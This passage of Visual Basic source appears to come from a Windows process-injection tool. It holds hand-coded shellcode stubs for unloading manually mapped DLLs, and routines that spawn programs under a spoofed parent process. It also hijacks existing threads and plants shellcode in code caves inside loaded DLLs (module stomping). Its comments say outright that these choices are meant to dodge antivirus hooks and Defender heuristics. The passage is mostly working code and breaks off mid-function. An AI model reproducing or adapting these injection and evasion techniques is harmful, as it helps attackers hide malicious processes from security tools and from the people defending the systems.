    '   4. xor eax, eax / ret — the return value is ignored by the caller.
    '
    ' 2 pushes + sub rsp, 38h keeps RSP % 16 == 0 at every CALL site — see
    ' the ManualMapStubX64 comment for the arithmetic.  0x38 = 56 = 32 shadow
    ' + 24 slack; nothing here needs stack args beyond that.  Total = 96 bytes.
    Private ReadOnly ManualMapUnloadStubX64 As Byte() = Convert.FromHexString(
        "53" &                          ' push rbx
        "56" &                          ' push rsi
        "4883EC38" &                    ' sub rsp, 38h  (ABI-align)
        "488BD9" &                      ' mov rbx, rcx
        "488B7328" &                    ' mov rsi, [rbx+40]  ; tlsCallbackArrayAddr
        "4885F6" &                      ' test rsi, rsi
        "741B" &                        ' jz skip_tls (+27)
        "488B06" &                      ' tls_loop: mov rax, [rsi]
        "4885C0" &                      ' test rax, rax
        "7413" &                        ' jz skip_tls (+19)
        "488B0B" &                      ' mov rcx, [rbx]     ; base
        "BA00000000" &                  ' mov edx, 0         ; DLL_PROCESS_DETACH
        "4D33C0" &                      ' xor r8, r8         ; NULL
        "FFD0" &                        ' call rax
        "4883C608" &                    ' add rsi, 8
        "EBE5" &                        ' jmp tls_loop (-27)
        "488B0B" &                      ' skip_tls: mov rcx, [rbx]
        "BA00000000" &                  ' mov edx, 0
        "4D33C0" &                      ' xor r8, r8
        "488B4308" &                    ' mov rax, [rbx+8]   ; dllMainVa
        "4885C0" &                      ' test rax, rax
        "7402" &                        ' jz +2 (skip call)
        "FFD0" &                        ' call rax
        "488B4B10" &                    ' mov rcx, [rbx+16]  ; pdataAddr
        "4885C9" &                      ' test rcx, rcx
        "740B" &                        ' jz done (+11)
        "488B4320" &                    ' mov rax, [rbx+32]  ; RtlDeleteFunctionTable
        "4885C0" &                      ' test rax, rax
        "7402" &                        ' jz done (+2)
        "FFD0" &                        ' call rax
        "33C0" &                        ' done: xor eax, eax
        "4883C438" &                    ' add rsp, 38h
        "5E" &                          ' pop rsi
        "5B" &                          ' pop rbx
        "C3")                           ' ret

    ' ── x86 manual-map unload stub ───────────────────────────────────────────
    ' __stdcall entry: params pointer at [esp+16] after 3 pushes.  No pdata
    ' block — x86 SEH uses the FS:0 chain, so there's nothing to unregister.
    '
    '   1. Iterate NULL-terminated TLS callback array when tlsArray != 0,
    '      calling each as __stdcall(base, DLL_PROCESS_DETACH, NULL).
    '   2. Call DllMain(base, DLL_PROCESS_DETACH, NULL) __stdcall if entry != 0.
    '   3. xor eax, eax / ret 4 — return value ignored, __stdcall pops.
    '
    ' Total = 56 bytes.
    Private ReadOnly ManualMapUnloadStubX86 As Byte() = Convert.FromHexString(
        "53" &                          ' push ebx
        "56" &                          ' push esi
        "57" &                          ' push edi
        "8B5C2410" &                    ' mov ebx, [esp+16]  ; params
        "8B33" &                        ' mov esi, [ebx]     ; imageBase
        "8B7B04" &                      ' mov edi, [ebx+4]   ; dllMainAddr
        "8B4B08" &                      ' mov ecx, [ebx+8]   ; tlsCallbackArray
        "85C9" &                        ' test ecx, ecx
        "7412" &                        ' jz dllmain (+18)
        "8B01" &                        ' tls_loop: mov eax, [ecx]
        "85C0" &                        ' test eax, eax
        "740C" &                        ' jz dllmain (+12)
        "6A00" &                        ' push 0             ; lpReserved
        "6A00" &                        ' push 0             ; DLL_PROCESS_DETACH
        "56" &                          ' push esi           ; base
        "FFD0" &                        ' call eax
        "83C104" &                      ' add ecx, 4
        "EBEE" &                        ' jmp tls_loop (-18)
        "85FF" &                        ' dllmain: test edi, edi
        "7407" &                        ' jz done (+7)
        "6A00" &                        ' push 0
        "6A00" &                        ' push 0
        "56" &                          ' push esi
        "FFD7" &                        ' call edi
        "33C0" &                        ' done: xor eax, eax
        "5F" &                          ' pop edi
        "5E" &                          ' pop esi
        "5B" &                          ' pop ebx
        "C20400")                       ' ret 4

    ' =========================================================================
    ' EXE spawn via CreateProcessW called inside the target process
    ' =========================================================================
    ' Makes the target process call CreateProcessW so the spawned EXE appears as
    ' a child of that process in the process tree.
    '
    ' dwCreationFlags defaults to CREATE_NEW_CONSOLE (0x10) so the spawned EXE
    ' gets its own visible window.  Pass 0x08000000 (CREATE_NO_WINDOW) for headless.
    Public Function InjectExeRemote(processId As Integer,
                                     exePath As String,
                                     Optional commandLine As String = Nothing,
                                     Optional dwCreationFlags As UInteger = &H10UI,
                                     Optional debugAction As Action(Of String) = Nothing) As InjectionResult
        If String.IsNullOrWhiteSpace(exePath) Then
            Return InjectionResult.Fail("EXE path is null or empty.")
        End If
        If Not IO.File.Exists(exePath) Then
            Return InjectionResult.Fail($"EXE not found on disk: ""{exePath}""")
        End If

        Dim is32 As Boolean = IsRemoteProcess32Bit(processId)

        ' Try kernelbase first — on Windows 10/11 it holds the real implementation;
        ' kernel32's entry point is a common AV hook target.
        Dim funcAddr As IntPtr = GetRemoteFunctionAddress(processId, "kernelbase.dll", "CreateProcessW", Nothing)
        Dim funcDll As String = "kernelbase.dll"
        If funcAddr = IntPtr.Zero Then
            funcAddr = GetRemoteFunctionAddress(processId, "kernel32.dll", "CreateProcessW", Nothing)
            funcDll = "kernel32.dll"
        End If
        If funcAddr = IntPtr.Zero Then
            Return InjectionResult.Fail("Could not resolve CreateProcessW in target process.")
        End If
        AppUtils.DebugLog("SpoofSpawn", $"Resolved CreateProcessW @ 0x{funcAddr.ToInt64():X} in PID {processId} (from {funcDll})", debugAction)

        Dim access As UInteger =
            PROCESS_CREATE_THREAD Or PROCESS_QUERY_LIMITED_INFORMATION Or
            PROCESS_VM_OPERATION Or PROCESS_VM_WRITE Or PROCESS_VM_READ
        Dim hProcess As IntPtr = OpenProcess(access, False, CUInt(processId))
        If hProcess = IntPtr.Zero Then
            Return InjectionResult.Fail($"OpenProcess failed for PID {processId}.", Marshal.GetLastWin32Error())
        End If

        ' sizeof(STARTUPINFOW):        x64 = 104, x86 = 68
        ' sizeof(PROCESS_INFORMATION): x64 = 24,  x86 = 16
        Dim siSize As Integer = If(is32, 68, 104)
        Dim piSize As Integer = If(is32, 16, 24)

        Dim remoteExePath As IntPtr = IntPtr.Zero
        Dim remoteCmdLine As IntPtr = IntPtr.Zero
        Dim remoteStructs As IntPtr = IntPtr.Zero

        Try
            ' Write EXE path (lpApplicationName)
            Dim exeBytes() As Byte = Encoding.Unicode.GetBytes(exePath & vbNullChar)
            remoteExePath = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(exeBytes.Length), MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
            If remoteExePath = IntPtr.Zero Then
                Return InjectionResult.Fail("VirtualAllocEx failed for EXE path string.", Marshal.GetLastWin32Error())
            End If
            Dim written As UInteger = 0
            If Not WriteProcessMemory(hProcess, remoteExePath, exeBytes, CUInt(exeBytes.Length), written) OrElse written = 0 Then
                Return InjectionResult.Fail("WriteProcessMemory failed for EXE path string.", Marshal.GetLastWin32Error())
            End If
            AppUtils.DebugLog("SpoofSpawn", $"Wrote EXE path to remote 0x{remoteExePath.ToInt64():X} ({written} bytes)", debugAction)

            ' Write command line if provided (lpCommandLine).  If either the alloc
            ' or the write fails, drop the pointer so CreateProcessW receives NULL
            ' instead of an address that either doesn't exist or holds garbage —
            ' NULL is a documented, well-defined lpCommandLine (CreateProcessW
            ' derives it from lpApplicationName in that case).
            If Not String.IsNullOrEmpty(commandLine) Then
                Dim cmdBytes() As Byte = Encoding.Unicode.GetBytes(commandLine & vbNullChar)
                remoteCmdLine = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(cmdBytes.Length), MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
                If remoteCmdLine = IntPtr.Zero Then
                    AppUtils.DebugLog("SpoofSpawn", $"VirtualAllocEx failed for command line (err={Marshal.GetLastWin32Error()}) — proceeding with NULL lpCommandLine.", debugAction)
                Else
                    If Not WriteProcessMemory(hProcess, remoteCmdLine, cmdBytes, CUInt(cmdBytes.Length), written) OrElse written = 0 Then
                        AppUtils.DebugLog("SpoofSpawn", $"WriteProcessMemory failed for command line (err={Marshal.GetLastWin32Error()}) — freeing and proceeding with NULL lpCommandLine.", debugAction)
                        VirtualFreeEx(hProcess, remoteCmdLine, 0UI, MEM_RELEASE)
                        remoteCmdLine = IntPtr.Zero
                    Else
                        AppUtils.DebugLog("SpoofSpawn", $"Wrote command line to remote 0x{remoteCmdLine.ToInt64():X}", debugAction)
                    End If
                End If
            End If

            ' Allocate STARTUPINFOW + PROCESS_INFORMATION back-to-back
            remoteStructs = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(siSize + piSize), MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
            If remoteStructs = IntPtr.Zero Then
                Return InjectionResult.Fail("VirtualAllocEx failed for STARTUPINFOW/PROCESS_INFORMATION.", Marshal.GetLastWin32Error())
            End If

            ' Write STARTUPINFOW with cb set (rest stays zero from committed page)
            Dim siBytes(siSize - 1) As Byte
            BitConverter.GetBytes(CUInt(siSize)).CopyTo(siBytes, 0)
            WriteProcessMemory(hProcess, remoteStructs, siBytes, CUInt(siSize), written)

            Dim remoteSiAddr As New IntPtr(remoteStructs.ToInt64())
            Dim remotePiAddr As New IntPtr(remoteStructs.ToInt64() + siSize)
            AppUtils.DebugLog("SpoofSpawn", $"STARTUPINFOW @ 0x{remoteSiAddr.ToInt64():X}  PROCESS_INFORMATION @ 0x{remotePiAddr.ToInt64():X}", debugAction)

            Dim gleAddr As IntPtr = GetRemoteFunctionAddress(processId, "kernel32.dll", "GetLastError", Nothing)
            If gleAddr = IntPtr.Zero Then
                gleAddr = GetRemoteFunctionAddress(processId, "kernelbase.dll", "GetLastError", Nothing)
            End If
            If gleAddr <> IntPtr.Zero Then AppUtils.DebugLog("SpoofSpawn", $"Resolved GetLastError @ 0x{gleAddr.ToInt64():X}", debugAction)

            ' CreateProcessW(lpApp, lpCmd, lpProcAttr, lpThreadAttr, bInherit, dwFlags, lpEnv, lpCurDir, lpSI, lpPI)
            Dim args() As Long = {
                remoteExePath.ToInt64(),
                remoteCmdLine.ToInt64(),
                0L, 0L, 0L,
                CLng(dwCreationFlags),
                0L, 0L,
                remoteSiAddr.ToInt64(),
                remotePiAddr.ToInt64()
            }

            Dim callResult = CallRemoteFunctionMultiArg(hProcess, funcAddr, args, gleAddr, is32, debugAction)
            AppUtils.DebugLog("SpoofSpawn", $"  CreateProcessW remote: retVal={callResult.ReturnValue} lastError={callResult.LastError} suspectNullArgs={callResult.SuspectNullOutputs}", debugAction)

            If Not callResult.Succeeded Then
                Return InjectionResult.Fail("Remote call to CreateProcessW did not complete (timed out or cancelled).")
            End If
            If callResult.ReturnValue = 0 Then
                Dim errCode As Integer = CInt(callResult.LastError)
                Dim msg As String = If(errCode = 0,
                    "CreateProcessW returned FALSE in target process with GetLastError=0 — likely blocked by an AV/EDR hook.",
                    "CreateProcessW returned FALSE in target process.")
                Return InjectionResult.Fail(msg, errCode)
            End If

            ' Read back PROCESS_INFORMATION to get spawned PID
            ' x64 layout: hProcess(8) hThread(8) dwProcessId(4) dwThreadId(4)
            ' x86 layout: hProcess(4) hThread(4) dwProcessId(4) dwThreadId(4)
            Dim piBytes(piSize - 1) As Byte
            Dim bytesRead As Integer = 0
            Dim pidOffset As Integer = If(is32, 8, 16)
            ' Previous version ignored Rpm's return value — on a transient
            ' failure (target just terminated, protection raised mid-call),
            ' piBytes stayed zero-initialized and we reported "spawned PID:
            ' 0" even though CreateProcessW itself had succeeded. Surface
            ' the real read failure instead.
            If Not Rpm(hProcess, remotePiAddr, piBytes, piSize, bytesRead) OrElse
               bytesRead < pidOffset + 4 Then
                Return InjectionResult.Fail(
                    $"CreateProcessW succeeded in target but could not read back PROCESS_INFORMATION " &
                    $"(RPM read {bytesRead}/{piSize} bytes).",
                    Marshal.GetLastWin32Error())
            End If
            Dim spawnedPid As UInteger = BitConverter.ToUInt32(piBytes, pidOffset)
            AppUtils.DebugLog("SpoofSpawn", $"CreateProcessW succeeded — spawned PID {spawnedPid}", debugAction)

            Return New InjectionResult With {
                .Succeeded = True,
                .Message = $"EXE spawn succeeded. Spawned PID: {spawnedPid}",
                .SpawnedProcessId = spawnedPid
            }
        Finally
            If remoteExePath <> IntPtr.Zero Then VirtualFreeEx(hProcess, remoteExePath, 0UI, MEM_RELEASE)
            If remoteCmdLine <> IntPtr.Zero Then VirtualFreeEx(hProcess, remoteCmdLine, 0UI, MEM_RELEASE)
            If remoteStructs <> IntPtr.Zero Then VirtualFreeEx(hProcess, remoteStructs, 0UI, MEM_RELEASE)
            CloseHandle(hProcess)
        End Try
    End Function

    ' Spawns exePath with its parent PID spoofed to processId using
    ' PROC_THREAD_ATTRIBUTE_PARENT_PROCESS.  Nothing is injected into the target —
    ' we just open it with PROCESS_CREATE_PROCESS and pass the handle as an
    ' attribute to our own local CreateProcessW call.  The spawned process will
    ' appear as a child of processId in task managers and ETW telemetry.
    Public Function InjectExeParentSpoof(processId As Integer,
                                          exePath As String,
                                          Optional commandLine As String = Nothing,
                                          Optional dwCreationFlags As UInteger = &H10UI,
                                          Optional debugAction As Action(Of String) = Nothing) As InjectionResult
        If String.IsNullOrEmpty(exePath) Then Return InjectionResult.Fail("EXE path is null or empty.")
        If Not IO.File.Exists(exePath) Then Return InjectionResult.Fail($"EXE not found on disk: ""{exePath}""")

        Dim hParent As IntPtr = OpenProcess(PROCESS_CREATE_PROCESS, False, CUInt(processId))
        If hParent = IntPtr.Zero Then
            Return InjectionResult.Fail($"OpenProcess(PROCESS_CREATE_PROCESS) failed for PID {processId}.", Marshal.GetLastWin32Error())
        End If

        Dim attrListPtr As IntPtr = IntPtr.Zero
        Dim attrListInitialized As Boolean = False   ' gates DeleteProcThreadAttributeList — calling
        ' Delete on an uninitialized buffer walks garbage as pointers and crashes.
        Dim parentHandleBuffer As IntPtr = IntPtr.Zero
        Dim pi As New PROCESS_INFORMATION_LOCAL()
        Try
            ' Two-phase init: first call gets required buffer size, second allocates and initialises.
            Dim attrListSize As IntPtr = IntPtr.Zero
            InitializeProcThreadAttributeList(IntPtr.Zero, 1UI, 0UI, attrListSize)

            attrListPtr = Marshal.AllocHGlobal(attrListSize)
            If Not InitializeProcThreadAttributeList(attrListPtr, 1UI, 0UI, attrListSize) Then
                Return InjectionResult.Fail("InitializeProcThreadAttributeList failed.", Marshal.GetLastWin32Error())
            End If
            attrListInitialized = True

            ' UpdateProcThreadAttribute takes a pointer to the parent handle value.
            parentHandleBuffer = Marshal.AllocHGlobal(IntPtr.Size)
            Marshal.WriteIntPtr(parentHandleBuffer, hParent)
            If Not UpdateProcThreadAttribute(attrListPtr, 0UI,
                                              New IntPtr(CLng(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS)),
                                              parentHandleBuffer, New UIntPtr(CULng(IntPtr.Size)),
                                              IntPtr.Zero, IntPtr.Zero) Then
                Return InjectionResult.Fail("UpdateProcThreadAttribute failed.", Marshal.GetLastWin32Error())
            End If

            Dim si As New STARTUPINFO_LOCAL_EX()
            si.cb = CUInt(Marshal.SizeOf(GetType(STARTUPINFO_LOCAL_EX)))
            si.lpAttributeList = attrListPtr
            AppUtils.DebugLog("SpoofSpawn", $"STARTUPINFO_LOCAL_EX.cb = {si.cb} bytes", debugAction)

            Dim ok As Boolean = CreateProcessLocalEx(
                exePath, commandLine,
                IntPtr.Zero, IntPtr.Zero,
                False, dwCreationFlags Or EXTENDED_STARTUPINFO_PRESENT,
                IntPtr.Zero, Nothing,
                si, pi)

            If Not ok Then
                Dim err As Integer = Marshal.GetLastWin32Error()
                Return InjectionResult.Fail("CreateProcessW (parent spoof) failed.", err)
            End If

            AppUtils.DebugLog("SpoofSpawn", $"Parent-spoof spawn succeeded — PID {pi.dwProcessId}", debugAction)
            Return New InjectionResult With {
                .Succeeded = True,
                .Message = $"EXE spawned (parent spoof). Spawned PID: {pi.dwProcessId}",
                .SpawnedProcessId = pi.dwProcessId
            }
        Finally
            If attrListPtr <> IntPtr.Zero Then
                If attrListInitialized Then DeleteProcThreadAttributeList(attrListPtr)
                Marshal.FreeHGlobal(attrListPtr)
            End If
            If parentHandleBuffer <> IntPtr.Zero Then Marshal.FreeHGlobal(parentHandleBuffer)
            If hParent <> IntPtr.Zero Then CloseHandle(hParent)
            If pi.hThread <> IntPtr.Zero Then CloseHandle(pi.hThread)
            If pi.hProcess <> IntPtr.Zero Then CloseHandle(pi.hProcess)
        End Try
    End Function

    ' Scans the target process's committed, image-backed (MEM_IMAGE) executable pages
    ' for a run of (stubLen + 32) or more consecutive zero or INT3 bytes — the kind of
    ' padding found at the end of DLL code sections.  Returns the address of the cave
    ' with a 16-byte lead margin, and copies the original bytes into originalBytes for
    ' restoration after the stub finishes.  Returns IntPtr.Zero if nothing suitable is
    ' found.
    Private Function FindModuleStompTarget(
            hProcess As IntPtr,
            stubLen As Integer,
            ByRef originalBytes As Byte(),
            Optional debugAction As Action(Of String) = Nothing,
            Optional startAfter As Long = 0,
            Optional low4GBOnly As Boolean = False) As IntPtr

        Const LEAD_BUFFER As Integer = 16
        Dim minRun As Integer = stubLen + LEAD_BUFFER + 16  ' total zeros needed
        Dim addr As Long = startAfter  ' resume scan from this address (0 = start of address space)
        Dim mbi As New MEMORY_BASIC_INFORMATION()
        Dim mbiSize As Integer = Marshal.SizeOf(mbi)

        Do While Vqe(hProcess, New IntPtr(addr), mbi, mbiSize) = mbiSize
            ' WOW64 targets: 32-bit EIP cannot address anything above 4 GB, so caves
            ' inside x64 emulation modules (wow64.dll, wow64cpu.dll, ntdll64.dll, all
            ' of which live above 4 GB) are unreachable.  Filter them out up front.
            If low4GBOnly AndAlso mbi.BaseAddress.ToInt64() >= &H100000000L Then
                Exit Do
            End If
            If mbi.State = MEM_COMMIT AndAlso mbi.Type = MEM_IMAGE AndAlso
               (mbi.Protect = PAGE_EXECUTE_READ OrElse mbi.Protect = PAGE_EXECUTE) Then
                Dim regionSize As Long = mbi.RegionSize.ToInt64()
                Dim readSize As Integer = CInt(Math.Min(regionSize, 131072))  ' cap at 128 KB
                If readSize >= minRun Then
                    Dim readBuf(readSize - 1) As Byte
                    Dim bytesRead As Integer = 0
                    If Rpm(hProcess, mbi.BaseAddress, readBuf, readSize, bytesRead) AndAlso bytesRead >= minRun Then
                        ' Skip the first page to avoid actively-executed entry-point code.
                        ' Also skip past the startAfter offset within this region so the retry
                        ' loop in the caller never re-finds an already-rejected cave: VirtualQueryEx
                        ' returns the same region for any address inside it, so without this the
                        ' scan would keep finding the same cave address on every retry.
                        Dim afterFirstPage As Integer = Math.Min(&H1000, bytesRead - minRun)
                        Dim afterStartAfterOff As Integer = 0
                        If startAfter > mbi.BaseAddress.ToInt64() Then
                            Dim offInRegion As Long = startAfter - mbi.BaseAddress.ToInt64()
                            afterStartAfterOff = CInt(Math.Min(CLng(bytesRead), offInRegion)) + 1
                        End If
                        Dim searchStart As Integer = Math.Max(afterFirstPage, afterStartAfterOff)
                        Dim runStart As Integer = -1
                        Dim runLen As Integer = 0
                        For i As Integer = searchStart To bytesRead - 1
                            Dim b As Byte = readBuf(i)
                            If b = 0 OrElse b = &HCC Then
                                If runLen = 0 Then runStart = i
                                runLen += 1
                                If runLen >= minRun Then
                                    Dim caveOffset As Integer = runStart + LEAD_BUFFER
                                    originalBytes = New Byte(stubLen - 1) {}
                                    Array.Copy(readBuf, caveOffset, originalBytes, 0, stubLen)
                                    Dim caveAddr As New IntPtr(mbi.BaseAddress.ToInt64() + caveOffset)
                                    AppUtils.DebugLog(
                                        $"Module stomp cave @ 0x{caveAddr.ToInt64():X}" &
                                        $" (image region base=0x{mbi.BaseAddress.ToInt64():X}" &
                                        $" size=0x{regionSize:X} prot=0x{mbi.Protect:X})",
                                        debugAction)
                                    Return caveAddr
                                End If
                            Else
                                runStart = -1
                                runLen = 0
                            End If
                        Next
                    End If
                End If
            End If
            Dim nextAddr As Long = mbi.BaseAddress.ToInt64() + mbi.RegionSize.ToInt64()
            If nextAddr <= addr Then Exit Do  ' overflow guard
            addr = nextAddr
        Loop

        AppUtils.DebugLog("ThreadHijack", "Module stomp:no suitable code cave found in image-backed pages.", debugAction)
        Return IntPtr.Zero
    End Function

    ' Hijacks an existing thread in the target process to call CreateProcessW, then
    ' restores the thread to its original execution.  No CreateRemoteThread is used —
    ' we write shellcode to remote RWX memory, suspend an existing thread, redirect
    ' its RIP/EIP to our stub (saving the original RIP/EIP as a return address on the
    ' stack), then resume.  The stub calls CreateProcessW, writes back retVal/lastError,
    ' and RETs to the original RIP/EIP.  We poll the retVal field until it changes from
    ' the sentinel value to confirm the stub has executed and the thread is restored.
    ' Supports both 64-bit and 32-bit (WOW64) targets — the arch-specific work is
    ' delegated to HijackThreadInjectExe64Impl / HijackThreadInjectExe32Impl.
    Public Function HijackThreadInjectExe(processId As Integer,
                                           exePath As String,
                                           Optional commandLine As String = Nothing,
                                           Optional dwCreationFlags As UInteger = &H10UI,
                                           Optional debugAction As Action(Of String) = Nothing) As InjectionResult
        If String.IsNullOrEmpty(exePath) Then Return InjectionResult.Fail("EXE path is null or empty.")
        If Not IO.File.Exists(exePath) Then Return InjectionResult.Fail($"EXE not found on disk: ""{exePath}""")

        ' 32-bit host cannot open/inspect a 64-bit target — we're only ever called
        ' from a 64-bit host in practice, but guard anyway so a mis-built binary
        ' fails cleanly instead of silently choosing the wrong context API.
        If Not IsCurrentProcess64Bit() Then
            Return InjectionResult.Fail("Thread hijack requires a 64-bit host process.")
        End If

        If IsRemoteProcess32Bit(processId) Then
            Return HijackThreadInjectExe32Impl(processId, exePath, commandLine, dwCreationFlags, debugAction)
        End If

        ' Resolve CreateProcessW in the target process (quiet).
        Dim funcAddr As IntPtr = GetRemoteFunctionAddress(processId, "kernelbase.dll", "CreateProcessW", Nothing)
        Dim funcDll As String = "kernelbase.dll"
        If funcAddr = IntPtr.Zero Then
            funcAddr = GetRemoteFunctionAddress(processId, "kernel32.dll", "CreateProcessW", Nothing)
            funcDll = "kernel32.dll"
        End If
        If funcAddr = IntPtr.Zero Then Return InjectionResult.Fail("Could not resolve CreateProcessW in target process.")
        AppUtils.DebugLog("ThreadHijack", $"Resolved CreateProcessW @ 0x{funcAddr.ToInt64():X} in PID {processId} (from {funcDll})", debugAction)

        ' ── Thread selection: prefer the thread with the highest RSP ──────────────
        ' Thread-pool workers park in NtWaitForWorkViaWorkerFactory with tiny stacks
        ' at low addresses (RSP ~ 0x10000–0x200000).  Main threads and real worker
        ' threads have stacks allocated high in the address space.  The thread with
        ' Thread selection priority:
        '   Tier 1 — thread owns at least one window (message-pump thread in GetMessage /
        '             MsgWaitForMultipleObjects).  These return to user-mode the moment we
        '             post WM_NULL to their queue.  Pick the one with the highest RSP.
        '   Tier 2 — no windows but highest RSP (last resort; may be stuck in a
        '             non-alertable kernel wait and never return within the timeout).
        Dim targetTid As UInteger = 0
        Dim bestRSP As Long = -1
        Dim bestIsUI As Boolean = False   ' True when targetTid owns at least one window
        Dim scanRaw As IntPtr = Marshal.AllocHGlobal(CONTEXT64_SIZE + 16)
        Try
            Dim scanAligned As IntPtr = New IntPtr((scanRaw.ToInt64() + 15) And Not 15L)
            Dim snap As IntPtr = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0UI)
            If snap <> New IntPtr(-1) Then
                Try
                    Dim te As New THREADENTRY32()
                    te.dwSize = CUInt(Marshal.SizeOf(te))
                    If Thread32First(snap, te) Then
                        Do
                            If te.th32OwnerProcessID = CUInt(processId) Then
                                ' Check whether this thread owns any windows before suspending.
                                Dim hasWnd As Boolean = False
                                EnumThreadWindows(te.th32ThreadID,
                                                  Function(hWnd As IntPtr, lp As IntPtr) As Boolean
                                                      hasWnd = True
                                                      Return False  ' one window is enough
                                                  End Function,
                                                  IntPtr.Zero)

                                Dim hScan As IntPtr = OpenThread(THREAD_SUSPEND_RESUME Or THREAD_GET_CONTEXT, False, te.th32ThreadID)
                                If hScan <> IntPtr.Zero Then
                                    If SuspendThread(hScan) <> UInteger.MaxValue Then
                                        Marshal.Copy(New Byte(CONTEXT64_SIZE - 1) {}, 0, scanAligned, CONTEXT64_SIZE)
                                        Marshal.WriteInt32(scanAligned, CTX_FLAGS_OFF, CInt(CONTEXT_FULL))
                                        If GetThreadContext(hScan, scanAligned) Then
                                            Dim rsp As Long = Marshal.ReadInt64(scanAligned, CTX_RSP_OFF)
                                            ' Prefer any UI thread over any non-UI thread.
                                            ' Within the same tier, take the highest RSP.
                                            Dim better As Boolean =
                                                (hasWnd AndAlso Not bestIsUI) OrElse
                                                (hasWnd = bestIsUI AndAlso rsp > bestRSP)
                                            If better Then
                                                bestRSP = rsp
                                                bestIsUI = hasWnd
                                                targetTid = te.th32ThreadID
                                            End If
                                        End If
                                        ResumeThread(hScan)
                                    End If
                                    CloseHandle(hScan)
                                End If
                            End If
                        Loop While Thread32Next(snap, te)
                    End If
                Finally
                    CloseHandle(snap)
                End Try
            End If
        Finally
            Marshal.FreeHGlobal(scanRaw)
        End Try

        If targetTid = 0 Then Return InjectionResult.Fail("No suitable thread found in target process.")
        AppUtils.DebugLog("ThreadHijack", $"Targeting thread ID {targetTid} (RSP=0x{bestRSP:X} isUI={bestIsUI})", debugAction)

        Dim access As UInteger = PROCESS_VM_OPERATION Or PROCESS_VM_WRITE Or PROCESS_VM_READ Or PROCESS_QUERY_LIMITED_INFORMATION Or SYNCHRONIZE
        Dim hProcess As IntPtr = OpenProcess(access, False, CUInt(processId))
        If hProcess = IntPtr.Zero Then
            Return InjectionResult.Fail($"OpenProcess failed for PID {processId}.", Marshal.GetLastWin32Error())
        End If

        Dim threadAccess As UInteger = THREAD_SUSPEND_RESUME Or THREAD_GET_CONTEXT Or THREAD_SET_CONTEXT Or THREAD_QUERY_INFORMATION
        Dim hThread As IntPtr = OpenThread(threadAccess, False, targetTid)
        If hThread = IntPtr.Zero Then
            CloseHandle(hProcess)
            Return InjectionResult.Fail($"OpenThread failed for TID {targetTid}.", Marshal.GetLastWin32Error())
        End If

        ' x64 only past this point (32-bit guarded above).
        Const argCount As Integer = 10  ' CreateProcessW
        ' Build with a placeholder address (1) to get the correct stub length for cave
        ' selection.  The real stub (with the actual remoteStruct address baked in) is
        ' built again after remoteStruct is allocated and replaces this one before writing.
        Dim stub() As Byte = BuildCallStub64(argCount, hijackStructAddr:=1)
        Dim stubLen As Integer = stub.Length
        Dim structSize As Integer = 32 + argCount * 8  ' header(funcAddr,gleAddr,retVal,lastErr) + args

        Const siSize As Integer = 104  ' sizeof(STARTUPINFOW) x64
        Const piSize As Integer = 24   ' sizeof(PROCESS_INFORMATION) x64
        Dim extraSize As Integer = 4096 + siSize + piSize

        Dim remoteBlob As IntPtr = IntPtr.Zero    ' stub code: image-backed cave (stomp) or anonymous alloc
        Dim remoteStruct As IntPtr = IntPtr.Zero  ' param struct — stays PAGE_READWRITE so stub can write retVal
        Dim remoteExtra As IntPtr = IntPtr.Zero   ' strings + STARTUPINFO + PROCESS_INFORMATION
        Dim rawCtx As IntPtr = IntPtr.Zero
        Dim origRIP As Long = 0
        Dim origRSP As Long = 0
        Dim origRCX As Long = 0
        Dim contextHijacked As Boolean = False
        Dim threadSuspended As Boolean = False       ' True between SuspendThread and (SetThreadContext + ResumeThread) or failure-path resume
        Dim stompOriginalBytes As Byte() = Nothing  ' original DLL bytes saved before stomping
        Dim isModuleStomp As Boolean = False         ' True when remoteBlob points into image-backed DLL memory
        Dim stompWritten As Boolean = False          ' True only if stub bytes were actually written to the cave
        Try
            ' Prefer module stomping: write the stub into a zero-padded code cave inside an
            ' already-loaded DLL's image-backed executable section.  Defender's
            ' "non-image-backed code execution" heuristic fires when anonymous MEM_PRIVATE
            ' memory calls into a Win32 API; execution originating from MEM_IMAGE memory
            ' (a real DLL) bypasses that check.
            Dim stompCave As IntPtr = FindModuleStompTarget(hProcess, stubLen, stompOriginalBytes, debugAction)
            If stompCave <> IntPtr.Zero Then
                remoteBlob = stompCave
                isModuleStomp = True
                AppUtils.DebugLog("ThreadHijack", "Module stomp:stub will execute from image-backed DLL memory.", debugAction)
            Else
                AppUtils.DebugLog("ThreadHijack", "No DLL code cave found — falling back to anonymous allocation (AV may detect).", debugAction)
                remoteBlob = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(stubLen), MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
                If remoteBlob = IntPtr.Zero Then Return InjectionResult.Fail("VirtualAllocEx failed for shellcode.", Marshal.GetLastWin32Error())
            End If

            remoteStruct = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(structSize), MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
            If remoteStruct = IntPtr.Zero Then Return InjectionResult.Fail("VirtualAllocEx failed for param struct.", Marshal.GetLastWin32Error())

            ' Stub is rebuilt with the real remoteStruct address AND the correct entry-RSP
            ' alignment flag AFTER we've suspended the thread and read origRSP — see below.

            remoteExtra = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(extraSize), MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
            If remoteExtra = IntPtr.Zero Then Return InjectionResult.Fail("VirtualAllocEx failed for strings/structs.", Marshal.GetLastWin32Error())

            ' Write EXE path string.
            Dim pathBytes() As Byte = System.Text.Encoding.Unicode.GetBytes(exePath & Chr(0))
            Dim remoteExePath As New IntPtr(remoteExtra.ToInt64())
            Dim written As UInteger = 0
            If Not WriteProcessMemory(hProcess, remoteExePath, pathBytes, CUInt(pathBytes.Length), written) Then
                Return InjectionResult.Fail("WriteProcessMemory failed for EXE path string.", Marshal.GetLastWin32Error())
            End If

            Dim remoteCmdLine As IntPtr = IntPtr.Zero
            Dim stringsEnd As Integer = ((pathBytes.Length + 7) \ 8) * 8
            If commandLine IsNot Nothing Then
                remoteCmdLine = New IntPtr(remoteExtra.ToInt64() + stringsEnd)
